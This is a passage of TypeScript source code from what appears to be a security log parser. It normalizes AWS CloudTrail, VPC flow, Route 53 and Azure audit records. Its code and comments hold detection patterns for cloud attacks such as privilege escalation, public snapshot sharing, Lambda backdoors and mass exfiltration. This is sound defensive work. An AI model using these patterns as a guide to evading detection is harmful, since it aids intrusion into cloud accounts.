  // guard below because AWS sends it with `requestParameters: null`: there is nothing
  // to request, the record exists to say it was done. Keyed on the calling account.
  if (ev === "SharedSnapshotVolumeCreated" || ev === "SharedSnapshotCopyInitiated") {
    const caller = String(obj?.userIdentity?.accountId ?? "");
    const owner = String(obj?.recipientAccountId ?? "");
    if (caller && owner && caller !== owner) return ` usedBy=${caller}`;
    return "";
  }
  if (!rp) return "";
  const rpStr = (() => { try { return JSON.stringify(rp); } catch { return ""; } })();
  if (!rpStr) return "";
  const m: string[] = [];
  // IAM privilege escalation — attaching/putting an admin policy or a wildcard-Allow doc.
  if (ev === "AttachUserPolicy" || ev === "AttachRolePolicy" || ev === "PutUserPolicy"
      || ev === "PutRolePolicy" || ev === "CreatePolicyVersion" || ev === "SetDefaultPolicyVersion") {
    if (/AdministratorAccess/.test(rpStr)
        || /"Action"\s*:\s*"\*"/.test(rpStr)
        || /arn:aws:iam::aws:policy\/AdministratorAccess/.test(rpStr)) m.push("AdministratorAccess");
  }
  // S3 bucket made public — AllUsers/AuthenticatedUsers grantee or a wildcard Principal.
  if (ev === "PutBucketAcl" || ev === "PutBucketPolicy") {
    if (/AllUsers/.test(rpStr)) m.push("AllUsers");
    else if (/AuthenticatedUsers/.test(rpStr)) m.push("AuthenticatedUsers");
    else if (/"Principal"\s*:\s*(?:"\*"|\{[^}]*"AWS"\s*:\s*"\*")/.test(rpStr)) m.push("Principal:*");
  }
  // Lambda backdoor — AddPermission grants invoke; surface "lambda" (+ wildcard principal).
  if (ev === "AddPermission") {
    m.push("lambda");
    if (/"[Pp]rincipal"\s*:\s*"\*"/.test(rpStr)) m.push("Principal:*");
  }
  // A SNAPSHOT OR MACHINE IMAGE HANDED OUT — the DIRECTION and the GRANTEE, which
  // together are the entire finding. What was here pushed the bare tokens `add` and
  // `userId`, and could see neither:
  //
  //   · `createVolumePermission.add[].group = "all"` — the snapshot made PUBLIC to
  //     every AWS account on earth, which is the worst case there is — carries no
  //     `userId`, so it surfaced NOTHING and composed to a message identical to…
  //   · `createVolumePermission.remove[]` — the REMEDIATION, somebody taking the
  //     share back — which also surfaced nothing. Granting and un-granting were
  //     byte-for-byte the same event to every rule downstream.
  //   · `ModifyImageAttribute` was not read at all, although `cloudTrailPoller` maps
  //     it to T1537. An AMI made public exposes a whole machine image and whatever
  //     was baked into it; measured, that record reached no rule in the library.
  //
  // A grantee equal to this account is a no-op, so it is labelled as such rather than
  // reported as an external share.
  if (ev === "ModifySnapshotAttribute" || ev === "ModifyImageAttribute") {
    const kind = ev === "ModifyImageAttribute" ? "image" : "snapshot";
    const perm = (rp as any).createVolumePermission ?? (rp as any).launchPermission;
    if (perm && typeof perm === "object") {
      const owner = String((obj as any)?.recipientAccountId ?? (obj as any)?.userIdentity?.accountId ?? "");
      for (const dir of ["add", "remove"]) {
        const side = (perm as any)[dir];
        if (side == null) continue;
        // `let s: string`, not `let s = ""`: both paths below assign, so an
        // initializer here is a finding the lint ratchet counts (it took this
        // file to 7 against a baseline of 6 and turned main red).
        let s: string; try { s = JSON.stringify(side); } catch { s = ""; }
        m.push(`${kind}Permission=${dir}`);
        if (/"group"\s*:\s*"all"/.test(s)) { m.push("group=all"); m.push("public"); }
        for (const uid of s.matchAll(/"userId"\s*:\s*"(\d{12})"/g)) {
          m.push(uid[1] === owner ? "granteeSelf" : `grantee=${uid[1]}`);
        }
      }
    }
  }
  // Organizations SCP guardrail removed — detach/delete of a service-control policy.
  if ((ev === "DetachPolicy" || ev === "DeletePolicy")
      && /SERVICE_CONTROL_POLICY|"policyId"\s*:\s*"p-|organizations/.test(rpStr)) {
    m.push("SCP"); m.push("organizations");
  }
  return m.length ? " " + m.join(" ") : "";
}

export function parseCloudTrail(obj: any): NormalizedLog | null {
  // Require BOTH a CloudTrail event name AND at least one CloudTrail-
  // distinctive sibling (eventSource ending in amazonaws.com, the
  // CloudTrail-shaped userIdentity wrapper, an eventVersion, or
  // requestParameters). Bare {eventName, sourceIPAddress} matches many
  // generic webhook payloads.
  if (!obj.eventName) return null;
  const looksAws = (typeof obj.eventSource === "string" && obj.eventSource.endsWith("amazonaws.com"))
    || obj.eventVersion
    || (typeof obj.userIdentity === "object" && (obj.userIdentity?.arn || obj.userIdentity?.type))
    || obj.requestParameters
    || obj.recipientAccountId
    // CloudTrail always emits eventTime+sourceIPAddress alongside a userIdentity wrapper.
    // The combo of all three + an eventName is distinctive enough to claim the record
    // even when arn/type are absent (e.g. ConsoleLogin events with bare userName).
    || (obj.eventTime && obj.sourceIPAddress && typeof obj.userIdentity === "object");
  if (!looksAws) return null;

  // A ConsoleLogin FAILURE is signalled by responseElements.ConsoleLogin==="Failure",
  // NOT errorCode — so key isError on both, or failed console logins carried no FAILED
  // marker and the login-failure/brute-force rules could never fire. MFAUsed==="No"
  // (additionalEventData) is surfaced as a compact ` MFA:No` token, gated on SUCCESS so
  // the "login without MFA" rule doesn't also fire on failed logins. Optional chaining
  // means missing nested objects yield undefined → false (no throw).
  const consoleLoginFailed = typeof obj.responseElements?.ConsoleLogin === "string"
    && obj.responseElements.ConsoleLogin.toLowerCase() === "failure";
  const noMfa = typeof obj.additionalEventData?.MFAUsed === "string"
    && obj.additionalEventData.MFAUsed.toLowerCase() === "no";
  const isError = !!obj.errorCode || consoleLoginFailed;
  const isSecurity = /IAM|STS|Auth|Login|Console|Access|Key|Policy|Security/i.test(
    `${obj.eventSource} ${obj.eventName} ${obj.errorCode || ""}`
  );

  return {
    timestamp: obj.eventTime ? vendorTime(obj.eventTime) : new Date(),
    source: obj.eventSource || "cloudtrail",
    level: isError ? "warn" : CT_EVASION.test(String(obj.eventName)) ? "warn" : "info",
    category: isSecurity ? "authentication" : "cloud",
    // FAILED marker is decoupled from errorCode (a ConsoleLogin failure has none, and
    // this avoids "FAILED: undefined"); ` MFA:No` appended only on a successful no-MFA login.
    // `eventSource` — the AWS service that emitted the call — reached `source`
    // and `application` but never the message, and rules match on `message`. It
    // is how `organizations.amazonaws.com` (org-level tampering) is told from
    // `iam.amazonaws.com`, and "AWS Organizations SCP Removed" requires exactly
    // `LeaveOrganization … organizations.amazonaws`: the rule was dark against a
    // record naming both facts. The API name alone does not carry the service.
    //
    // The separator was also unconditional, so a non-error event left a trailing
    // space ("LeaveOrganization by arn:…:user/jmalik ") or a gap before the next
    // marker — the visible hole where the FAILED clause would have gone.
    message: [`${obj.eventName} by ${obj.userIdentity?.arn || obj.userIdentity?.userName || "unknown"}`,
              obj.eventSource ? `service=${obj.eventSource}` : "",
              isError ? `FAILED${obj.errorCode ? `: ${obj.errorCode}` : ""}` : "",
             ].filter(Boolean).join(" ")
      + `${noMfa && !consoleLoginFailed ? " MFA:No" : ""}${cloudTrailResourceMarker(obj)}${cloudTrailReqMarkers(obj)}${cloudTrailSemanticMarkers(obj)}${cloudTrailTargetMarkers(obj)}`,
    // Alibaba ActionTrail is CloudTrail-shaped and lands here, but it spells the
    // field `sourceIpAddress` (lowercase p). Reading only AWS's casing dropped the
    // caller IP from the entire Alibaba stream — including RAM CreateAccessKey
    // (persistence via a new long-lived credential) and DeleteTrail (audit-log
    // tampering) — so no geo/ASN enrichment, no threat-intel match, no
    // impossible-travel or per-IP correlation, and no way to pivot from an alert
    // to everything else that IP touched.
    sourceIp: safeIp(obj.sourceIPAddress ?? obj.sourceIpAddress),
    // `user` is the ACTOR. The TARGET of an identity mutation — who the access key
    // was created for, which role was assumed, whose policy was attached — lives in
    // requestParameters and was dropped, so CreateAccessKey for a backdoor principal
    // was indistinguishable from a user rotating their own key. Surfaced in the
    // message (see targetMarkers) rather than overwriting the actor.
    user: safeUser(obj.userIdentity?.userName || obj.userIdentity?.arn),
    application: obj.eventSource,
    // The AWS API operation is the canonical detection pivot — ConsoleLogin,
    // AssumeRole, AttachUserPolicy, etc. — so detection rules can match on
    // action=ConsoleLogin instead of a substring scan over message.
    // `action` is this schema's VERDICT field — the CSV synonym map spells it
    // out (`outcome: "action"`) and 225 rule predicates read it that way. Putting
    // the API name here made a DENIED call byte-identical to a successful one on
    // the only field a rule can ask "was this allowed?", and CloudTrail's denial
    // is not recoverable from `fields.outcome` either: it lives in `errorCode`,
    // which the generic extractor never looks at. An AccessDenied on
    // sts:AssumeRole is one of the highest-signal events AWS emits — it is a
    // privilege-escalation attempt — and it was indistinguishable from a routine
    // role assumption. Report the verdict on failure; keep the API name on
    // success, where the operation-name rules expect it. Either way the API name
    // stays in `message` and in `fields.operation`.
    action: obj.errorCode
      ? (/AccessDenied|Unauthorized|Forbidden|NotAuthorized/i.test(String(obj.errorCode)) ? "block" : "fail")
      : obj.eventName,
    // The S3 object identity reached the MESSAGE (`bucket=…  objectKey=…`, see
    // cloudTrailReqMarkers) and stopped there. `fields` is what becomes the
    // normalized payload, and `resolveFilePath` already lists `objectKey` among
    // the cloud-storage spellings it maps to `file.path` — it was never handed
    // one. Measured on a real `GetObject` data event: `file` normalized to null
    // and `labels` held `operation` alone, so a rule counting DISTINCT objects
    // downloaded (`uniqueField: "object_key"`, which resolves through
    // `file.path`) resolved every candidate to "" and counted ZERO no matter
    // how many objects were pulled. That is the mass-exfiltration signal for
    // cloud storage, and it could not fire.
    fields: {
      operation: String(obj.eventName ?? ""),
      // isError already counts a ConsoleLogin "Failure" (it has no errorCode);
      // keying the outcome on errorCode alone made a failed console login a
      // success in event.outcome (2026-10-14).
      outcome: isError ? "failure" : "success",
      ...(typeof obj.requestParameters?.bucketName === "string" && obj.requestParameters.bucketName
        ? { bucket: obj.requestParameters.bucketName } : {}),
      // The DETECTION identity of the object. It used to be the first 200
      // characters, which is a display bound: two 215-character keys sharing a
      // 200-character prefix became the same value, so a rule counting DISTINCT
      // objects downloaded counted them as one and mass exfiltration under a
      // long prefix could not reach its threshold (audit M-05). The readable
      // head is kept; a digest of the WHOLE key is appended when it is clipped.
      ...(typeof obj.requestParameters?.key === "string" && obj.requestParameters.key
        ? { objectKey: canonicalObjectIdentity(obj.requestParameters.key) } : {}),
      // The cloud tenancy of the call, under the key names the ExNorm ingest
      // lists for `cloud.*` already read. CloudTrail is AWS by definition, so
      // the provider is stated rather than inferred from a value — which is how
      // `awsRegion` once became `cloud.provider = "us-east-1"`.
      cloudProvider: "aws",
      ...(typeof (obj.recipientAccountId ?? obj.userIdentity?.accountId) === "string"
        && (obj.recipientAccountId ?? obj.userIdentity?.accountId)
        ? { accountId: String(obj.recipientAccountId ?? obj.userIdentity?.accountId) } : {}),
      ...(typeof obj.awsRegion === "string" && obj.awsRegion ? { cloud_region: obj.awsRegion } : {}),
      ...(typeof obj.eventSource === "string" && obj.eventSource ? { cloud_service: obj.eventSource } : {}),
    },
    // CloudTrail's recipientAccountId is the target AWS account, and it used to
    // be promoted to `hostname` "so cross-account abuse is visible in the
    // standard field" — because at the time no column meant an account. The
    // cost was a fleet of machines named `123456789012`: eleven corpus records
    // reached storage with `host.hostname` and `host.name` set to an AWS
    // account number, so every asset view, every "which machine" query and
    // every host-keyed correlation carried an account id as a host.
    //
    // `cloud.account.id` is now a first-class ExNorm field and its ingest list
    // names `recipientAccountId` outright, so the motive is served better by
    // the column that means it — and a CloudTrail API call genuinely has no
    // host, which an empty host column states honestly. The region, service and
    // provider come along with it; the backfill in postParseBackfills would
    // find all four from the raw line anyway, and stating them here is what
    // makes this parser's own answer the authoritative one.
    hostname: undefined,
    rawLine: JSON.stringify(obj),
    parserUsed: "cloudtrail",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 21. AWS VPC Flow Logs
//    version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status
// ══════════════════════════════════════════════════════════════════════════════

export function parseVPCFlowLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  const fields = line.split(/\s+/);
  if (fields.length < 14 || fields[0] === "version") return null;
  // The guard used to be exactly the line above: any non-JSON line with
  // fourteen or more whitespace-separated tokens was an AWS VPC flow log. That
  // is most syslog. macOS unified log, Cisco ASA, Meraki, Juniper SRX and the
  // AWS ALB access log were all claimed by this parser, and only dispatch order
  // kept them out — a record that reached here first came back with a random
  // token in `sourceIp`, `action: "allowed"` because field 12 was not the
  // literal REJECT, and a timestamp built from parseInt() of whatever sat at
  // field 10. Wrong values, confidently stated, from a parser the record has
  // nothing to do with.
  //
  // The v2 flow record has a fixed grammar, so read it instead of counting
  // words: version, 12-digit account id, eni- interface, the ACCEPT/REJECT
  // verdict and the OK/NODATA/SKIPDATA log status. Requiring the interface id
  // OR the version+account pair keeps the custom field orders that still lead
  // with those three, while the verdict and status pin the tail.
  const looksLikeFlow =
    (/^eni-[0-9a-f]+$/i.test(fields[2] ?? "")
      || (/^[2-9]$/.test(fields[0] ?? "") && /^\d{12}$/.test(fields[1] ?? "")))
    // A NODATA/SKIPDATA record carries `-` for the verdict and the addresses,
    // because nothing was captured in that window. It is still a flow record
    // and is still claimed — but it states no verdict, so neither does this.
    // The old code claimed it too and then reported `action: "allowed"`,
    // because `-` is not the literal REJECT: an enforcement decision invented
    // for an interval in which no traffic was even sampled.
    && /^(?:ACCEPT|REJECT|-)$/.test(fields[12] ?? "")
    && /^(?:OK|NODATA|SKIPDATA)$/.test(fields[13] ?? "");
  if (!looksLikeFlow) return null;

  const action = fields[12]; // ACCEPT, REJECT, or "-" on a NODATA record

  return {
    timestamp: fields[10] ? vendorTime(parseInt(fields[10]) * 1000) : new Date(),
    source: "vpc-flow",
    level: action === "REJECT" ? "warn" : "info",   // NODATA is not a warning
    category: "firewall",
    // AWS writes `-` for every field it has no value for, so a NODATA record
    // rendered as "- - -:- → -:- (- packets, - bytes)" — six placeholders
    // asserted as facts. Same convention, and same treatment, as Zeek's null
    // token: a `-` is an absent field, not a value.
    message: (() => {
      const v = (x?: string) => (x && x !== "-" ? x : "");
      const ep = (ip?: string, port?: string) =>
        v(ip) ? `${v(ip)}${v(port) ? `:${v(port)}` : ""}` : "";
      const src = ep(fields[3], fields[5]), dst = ep(fields[4], fields[6]);
      const pkts = v(fields[8]), bytes = v(fields[9]);
      return [
        v(action) || fields[13],                       // the verdict, else OK/NODATA
        v(fields[7]),
        src && dst ? `${src} → ${dst}` : src || dst,
        pkts && bytes ? `(${pkts} packets, ${bytes} bytes)` : "",
        v(action) ? "" : `interface=${v(fields[2])}`,  // a NODATA row's only subject
      ].filter(Boolean).join(" ");
    })(),
    sourceIp: safeIp(fields[3]),
    destinationIp: safeIp(fields[4]),
    port: safePort(fields[6]),
    protocol: safeProto(fields[7] === "6" ? "tcp" : fields[7] === "17" ? "udp" : fields[7]),
    action: action === "REJECT" ? "blocked" : action === "ACCEPT" ? "allowed" : undefined,
    rawLine: line,
    parserUsed: "vpcflow",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 21b. AWS Route 53 public DNS query logs (CloudWatch Logs export)
//    log-format-version query-timestamp hosted-zone-id query-name query-type
//    response-code protocol edge-location resolver-ip edns-client-subnet
//    e.g. 1.0 2026-08-08T14:22:31Z Z9F3C1B2D8E7A4 c2.example. A NOERROR UDP fra53-c2 203.0.113.99 -
// DNS query telemetry is prime detection material (C2 domains, DGA bursts,
// NXDOMAIN floods) and had NO parser — every line fell to raw.
// ══════════════════════════════════════════════════════════════════════════════
export function parseRoute53QueryLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  const m = line.match(
    /^(1\.\d)\s+(\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z)\s+(Z[A-Z0-9]{4,})\s+(\S+)\s+(A|AAAA|CNAME|MX|TXT|NS|PTR|SRV|SOA|CAA|DS|DNSKEY|ANY|HTTPS|SVCB)\s+(NOERROR|NXDOMAIN|SERVFAIL|REFUSED|FORMERR|NOTIMP)\s+(UDP|TCP)\s+(\S+)\s+(\S+)/i,
  );
  if (!m) return null;
  const [, , ts, zone, qname, qtype, rcode, proto, edge, resolverIp] = m;
  return {
    timestamp: vendorTime(ts),
    source: "route53",
    // SERVFAIL is an infrastructure fault; NXDOMAIN is only interesting in
    // aggregate (DGA detection is a rule's job, not a per-line verdict).
    level: rcode.toUpperCase() === "SERVFAIL" ? "warn" : "info",
    category: "dns",
    message: `${qtype.toUpperCase()} ${qname.replace(/\.$/, "")} ${rcode.toUpperCase()} zone=${zone} edge=${edge}`,
    sourceIp: safeIp(resolverIp),
    protocol: safeProto(proto.toLowerCase()),
    rawLine: line,
    parserUsed: "route53-query",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 22. Azure Activity / Diagnostic Logs
// ══════════════════════════════════════════════════════════════════════════════

// Azure Monitor diagnostic categories that carry a SIGN-IN record. Each has its
// own shape but all are handled by parseAzureADSignIn.
/**
 * The Azure operation this record names, in whichever shape it arrived.
 *
 * `operationName` is a plain string in the diagnostic (Event Hub / Log
 * Analytics) export and a `{value, localizedValue}` in the Azure Monitor REST
 * API and `az monitor activity-log list`. `authorization.action` is the same
 * verb on records that carry the authorization block instead. Rules key on this
 * string, so getting it wrong is not a cosmetic loss — it is the difference
 * between "roleAssignments/write" and "[object Object]".
 */
/**
 * The discriminating facts of an ARM write, from the Activity Log request body.
 *
 * An administrative Activity Log record states WHAT operation ran and whether
 * it succeeded, and puts the thing that actually matters — which role, to whom,
 * at what scope — in `properties.requestbody`, a JSON string nothing read. So
 * every role assignment in the tenant produced the identical message
 * `Microsoft.Authorization/roleAssignments/write Succeeded`: a grant of Owner
 * over the whole subscription and a grant of Reader on one storage account were
 * the same string, and no rule could tell them apart. That is the same defect,
 * and the same fix, as the AAD `modifiedProperties` work above.
 *
 * ALLOW-LISTED, NOT DUMPED. The request body is the caller's payload, and for
 * some operations it carries secret material outright —
 * `Microsoft.KeyVault/vaults/secrets/write` puts the secret VALUE in it. So
 * this names the fields it wants rather than rendering the body, and a field
 * added to ARM next year is silently ignored instead of silently exfiltrated
 * into the message, the alert, and every downstream copy of both.
 */
export function _azureArmFacts(obj: any): string {
  const bodyText = obj?.properties?.requestbody ?? obj?.properties?.requestBody;
  let body: any = bodyText;
  if (typeof bodyText === "string") {
    if (bodyText.length > 20_000) return "";
    try { body = JSON.parse(bodyText); } catch { return ""; }
  }
  if (!body || typeof body !== "object") return "";
  const props = (body as any).Properties ?? (body as any).properties ?? body;
  const pick = (k: string): string => {
    for (const src of [props, body] as any[]) {
      if (!src || typeof src !== "object") continue;
      for (const key of Object.keys(src)) {
        if (key.toLowerCase() === k.toLowerCase()) {
          const v = (src as any)[key];
          if (typeof v === "string" || typeof v === "number") return String(v);
        }
      }
    }
    return "";
  };
  const out: string[] = [];
  // The role is identified by a GUID in an ARM path; the GUID is the stable
  // part and the part the built-in roles are documented by.
  const role = pick("RoleDefinitionId");
  if (role) out.push(`roleDefinitionId=${(role.split("/").pop() || role).slice(0, 64)}`);
  const pt = pick("PrincipalType");
  if (pt) out.push(`principalType=${pt.slice(0, 32)}`);
  // Scope is the blast radius: `/subscriptions/x` is the whole subscription,
  // `/providers/Microsoft.Management/managementGroups/y` is every subscription
  // under it. An analyst cannot triage the grant without it.
  const scope = pick("Scope") || (typeof obj?.authorization?.scope === "string" ? obj.authorization.scope : "");
  if (scope) out.push(`scope=${scope.slice(0, 200)}`);
  return out.join(" ");
}

export function _azureOp(obj: any): string {
  return azureText(obj?.operationName) || azureText(obj?.authorization?.action) || "";
}

export function _azureFailed(obj: any): boolean {
  const rt = obj?.resultType;
  if (typeof rt === "number") return rt !== 0;
  if (typeof rt === "string") {
    const t = rt.trim();
    if (/^\d+$/.test(t)) return t !== "0";
    if (/^(?:fail|failure|error|denied)/i.test(t)) return true;
  }
  const ec = obj?.properties?.status?.errorCode;
  if (typeof ec === "number") return ec !== 0;
  if (typeof ec === "string" && /^\d+$/.test(ec)) return ec !== "0";
  // The Activity Log's REST/CLI export carries no resultType at all — the
  // outcome is `status` (and `subStatus`), each a {value, localizedValue}. With
  // only resultType consulted, a "Failed" role-assignment write and a
  // successful one were the same `info` record.
  const st = azureText(obj?.status);
  if (/^(?:fail|error|denied)/i.test(st)) return true;
  return String(obj?.properties?.result ?? "").toLowerCase() === "failure";
}

// The principals an Azure AD audit event was performed ON. `initiatedBy` names
// the admin who acted; targetResources names the account it happened to, and
// that is the half that identifies the event. Only User/ServicePrincipal/Group
// targets are taken — an audit record also lists the directory objects and
// policies touched, and folding those in would bury the principal.
export function _aadTargets(obj: any): string[] {
  const trs = Array.isArray(obj?.properties?.targetResources) ? obj.properties.targetResources
    : Array.isArray(obj?.targetResources) ? obj.targetResources : [];
  const out: string[] = [];
  for (const tr of trs) {
    const t = String(tr?.type ?? "");
    if (t && !/^(User|ServicePrincipal|Group|Application|Device)$/i.test(t)) continue;
    const name = tr?.userPrincipalName ?? tr?.displayName;
    if (typeof name === "string" && name && !out.includes(name)) out.push(name);
    if (out.length >= 5) break;
  }
  return out;
}

export const _AAD_SIGNIN_CATEGORIES = new Set([
  "SignInLogs",
  "NonInteractiveUserSignInLogs",
  "ServicePrincipalSignInLogs",
  "ManagedIdentitySignInLogs",
  "ADFSSignInLogs",
]);

export function parseAzureLog(obj: any): NormalizedLog | null {
  // A Key Vault diagnostic record has a DEDICATED parser that reads the
  // failure semantics this generic view flattens: resultType "Unauthorized"
  // on a SecretGet rendered here as level info / action SecretGet — an
  // access-denied on secret material, filed as routine. Defer that shape.
  if (typeof obj?.resourceId === "string" && /MICROSOFT\.KEYVAULT/i.test(obj.resourceId)
      && obj?.operationName && obj?.resultType) return null;
  // resourceId / tenantId alone are too generic (every IaaS tool uses
  // them). Require an Azure-distinctive shape: the '/subscriptions/'
  // resource-id prefix, callerIpAddress, identity.claims, an Azure
  // properties wrapper, or operationName + a result token.
  const isAzureResourceId = typeof obj.resourceId === "string"
    && /^\/subscriptions\/[\w-]+/i.test(obj.resourceId);
  if (
    !isAzureResourceId
    && !obj.callerIpAddress
    && !obj.identity?.claims
    && !(obj.properties && (obj.properties.clientIpAddress || obj.properties.callerIpAddress || obj.properties.requestUri || obj.properties.tenantId))
    && !(obj.operationName && (obj.resultType || obj.resultDescription))
    && !(obj.tenantId && obj.correlationId)
    // Azure AD audit-log export: operationName + properties.initiatedBy
    // ({user:safeUser({userPrincipalName, ipAddress})}) — the AuditLogs diagnostic
    // stream carries neither resourceId nor resultType at top level.
    && !(obj.operationName && obj.properties?.initiatedBy)
  ) {
    return null;
  }

  // EVERY Azure Monitor diagnostic record carries a `/subscriptions/...`
  // resourceId, so this generic parser's own gate matches all of them — and it
  // is dispatched roughly 2,000 lines ahead of every resource-specific Azure
  // parser. The result was that AKS kube-audit, Azure Firewall, Storage/Blob
  // and Key Vault records were all flattened to a bare operation name by the
  // generic handler, and the parsers written to read their actual contents were
  // unreachable. Each of those keys on `category`, which is the correct
  // discriminator and is narrow, so defer to them here — the same shape as the
  // batch-stub deferrals. Falls through to the generic handling when none
  // claims, so nothing that previously parsed stops parsing.
  {
    const specific = parseAzureAKSAuditJson(obj)
      ?? parseAzureFirewallJson(obj)
      ?? parseAzureBlobJson(obj);
    if (specific) return specific;
  }

  const initiator = obj.properties?.initiatedBy?.user || obj.properties?.initiatedBy?.app;
  // identity.claims keys are full claim URIs (…/identity/claims/name,
  // …/claims/upn) — look the principal up by URI suffix, not bare key.
  const claims = obj.identity?.claims;
  const claimUser = claims && typeof claims === "object"
    // The UPN before the display name: an Activity Log record carries both
    // (`name: "Maria Reyes"` beside `…/claims/upn: mreyes@corp.example`), and
    // "Maria Reyes" joins with no sign-in, audit or endpoint record.
    ? claims.upn
      ?? (Object.entries(claims).find(([k]) => /\/upn$/i.test(k))?.[1] as string | undefined)
      ?? claims.name
      ?? (Object.entries(claims).find(([k]) => /\/(?:name|email|emailaddress)$/i.test(k))?.[1] as string | undefined)
    : undefined;

  // Sign-in diagnostics have a dedicated parser that reads the sign-in semantics
  // properly — but it is defined LATER in the file, and parseJSON dispatches in
  // source order, so this parser claimed every SignInLogs record first and the
  // specialist never ran. The cost was severe and silent: a FAILED Azure AD
  // sign-in came out `info`/`SignInLogs` with action "Sign-in activity" — byte
  // for byte the same shape as a SUCCESS — so password-spray and brute-force
  // content had nothing to key on. Hand sign-in categories over; fall through if
  // the specialist declines.
  if (_AAD_SIGNIN_CATEGORIES.has(String(obj.category ?? ""))) {
    const signIn = parseAzureADSignIn(obj);
    if (signIn) return signIn;
  }
  // Same shadowing shape: an NSG flow record carries resourceId + category, so this
  // parser claimed it and emitted an EMPTY message with no addresses, no ports and
  // no ALLOW/DENY decision — the entire content of a flow log. parseAzureNSGFlowJson
  // decodes the flowTuples CSV properly but sits later in the file.
  if (String(obj.category ?? "") === "NetworkSecurityGroupFlowEvent" || obj.nsgName || obj.nsg_name) {
    const nsg = parseAzureNSGFlowJson(obj);
    if (nsg) return nsg;
  }

  return {
    timestamp: obj.time ? vendorTime(obj.time) : new Date(),
    // `source` is a low-cardinality origin label and a groupBy dimension on the
    // analytics endpoints (routes.ts ?groupBy=source). Putting the full ARM
    // resource path here — a ~120-char per-VM/per-vault/per-tenant string —
    // meant every Azure resource became its own group, so "top sources"
    // degenerated into a list of one-event resources and the aggregate "azure
    // produced N events" was unreachable. Every other parser emits a short
    // vendor token; Azure now does too. The resource itself is not lost: the
    // name lands on `hostname` (below) and the full id stays in rawLine.
    source: "azure",
    // Precedence: === binds tighter than ||, and || tighter than ?:. The parens
    // are load-bearing — without them the expression was
    //   normalizeLevel( (obj.level || resultType==="Failure" || result==="failure") ? "warn" : "info" )
    // so obj.level was only a truthiness GATE and normalizeLevel never saw the real
    // Azure severity string. Azure Activity entries always carry level
    // ("Critical"/"Error"/"Warning"/"Informational"/…), so every event collapsed to
    // "warn" — a Critical VM/Key-Vault delete was downgraded out of the HIGH lane and
    // benign Informational events were inflated. Pass obj.level INTO normalizeLevel,
    // with the result-based value only as a fallback when level is absent (some
    // diagnostic exports omit it).
    // resultType is NOT always the word "Failure": Azure writes a numeric error
    // code string for sign-in-shaped records ("0" success, "50126" bad password)
    // and a word for Activity records. Comparing only against "Failure" meant
    // every numeric failure read as a success. `properties.status.errorCode` is
    // the same trap in numeric form — and 0 being falsy makes a naive truthiness
    // check call a SUCCESS a failure, so it is compared explicitly.
    level: normalizeLevel(obj.level || (_azureFailed(obj) ? "warn" : "info")),
    // azureText, because `category` is ALSO a {value, localizedValue} in the
    // REST/CLI export. Left raw it became the object, which the house fold then
    // rendered as a category no filter could ever name.
    category: azureText(obj.category) || "cloud",
    // Surface AAD audit `modifiedProperties` (the changed values — consent scopes,
    // conditional-access state, role names, etc.) into the message. They carry the
    // actual security signal (e.g. which OAuth permissions were granted, whether a CA
    // policy was disabled), and detection rules regex the message; without them the
    // operationName alone ("Consent to application success") can't distinguish a
    // high-risk Mail.Read grant from a benign one, leaving those rules inert.
    // …and the OBJECT of the action, which was never read. `initiatedBy` gave the
    // admin; `targetResources[].userPrincipalName` gives the account it was done
    // TO, and without it every "Add user success" in the tenant is the identical
    // string — you cannot answer "which accounts were created last week" from
    // these records at all. Worse for role grants: the modifiedProperties fix
    // already surfaced `Role.DisplayName="Global Administrator"`, so the record
    // said someone had become Global Administrator without saying who. Same
    // reasoning the Okta parser already applies to its own `target` array.
    // `_azureOp`, not `obj.operationName` — see azureText. Interpolating the
    // REST/CLI export's object into this template produced the literal string
    // "[object Object]" as the operation, which is the whole security content
    // of an Activity Log record. And the outcome falls back to `status` for the
    // same reason _azureFailed does: that export has no resultType.
    message: `${_azureOp(obj)} ${obj.resultDescription || obj.resultType || obj.properties?.result || azureText(obj.status) || ""} ${
      _azureArmFacts(obj) ? `${_azureArmFacts(obj)} ` : ""
    }${
      _aadTargets(obj).length ? `target=${_aadTargets(obj).join(",")} ` : ""
    }${
      (Array.isArray(obj.properties?.targetResources) ? obj.properties.targetResources : [])
        .flatMap((tr: any) => Array.isArray(tr?.modifiedProperties) ? tr.modifiedProperties : [])
        .map((mp: any) => `${mp?.displayName ?? ""}=${mp?.newValue ?? mp?.oldValue ?? ""}`)
        .join(" ")
    }`.replace(/\s+/g, " ").trim(),
    // SignInLogs / AuditLogs diagnostic exports carry the client address in
    // properties.ipAddress rather than callerIpAddress.
    // Every spelling above is the DIAGNOSTIC-EXPORT shape, where the payload
    // hangs off `properties`. Log Analytics flattens the same events into table
    // columns — SigninLogs and AuditLogs both expose `UserPrincipalName` and
    // `IPAddress` at the top level — and a record in that shape reached this
    // parser (operationName matches) and then lost both the account and the
    // address, because nothing here looked outside `properties`.
    sourceIp: safeIp(obj.callerIpAddress || obj.properties?.clientIpAddress || obj.properties?.callerIpAddress)
        || obj.properties?.ipAddress || initiator?.ipAddress
        || safeIp(obj.IPAddress || obj.ipAddress),
    user: safeUser(obj.caller || claimUser || obj.identity?.claim?.email || obj.identity?.claim?.upn || obj.identity?.claim?.name)
        || obj.properties?.userPrincipalName || obj.properties?.userDisplayName
        || initiator?.userPrincipalName || initiator?.displayName
        || safeUser(obj.UserPrincipalName || obj.userPrincipalName),
    // operationName is the canonical Azure verb (Add user / Delete role /
    // Microsoft.Compute/virtualMachines/write) — surface it for rules.
    action: _azureOp(obj) || obj.properties?.activityDisplayName || undefined,
    // The affected resource — the trailing segment of the ARM id (…/VIRTUALMACHINES/WEB01
    // → WEB01). Skipped when the id ends at a provider namespace
    // (/tenants/<id>/providers/Microsoft.aadiam), which names a service, not a resource.
    hostname: (() => {
      const segs = String(obj.resourceId ?? "").split("/").filter(Boolean);
      const last = segs[segs.length - 1];
      if (!last || segs.length < 2 || /^microsoft\./i.test(last)) return undefined;
      return segs[segs.length - 2]?.toLowerCase() === "providers" ? undefined : last;
    })(),
    // `targetUser` is the established key for the object of an action — the
    // detection-field extractor already populates it from text logs, and the
    // Okta parser sets it from its own target array. Setting it here lets a rule
    // group by "whose account was changed" rather than only by who did it.
    fields: (() => {
      const tgts = _aadTargets(obj);
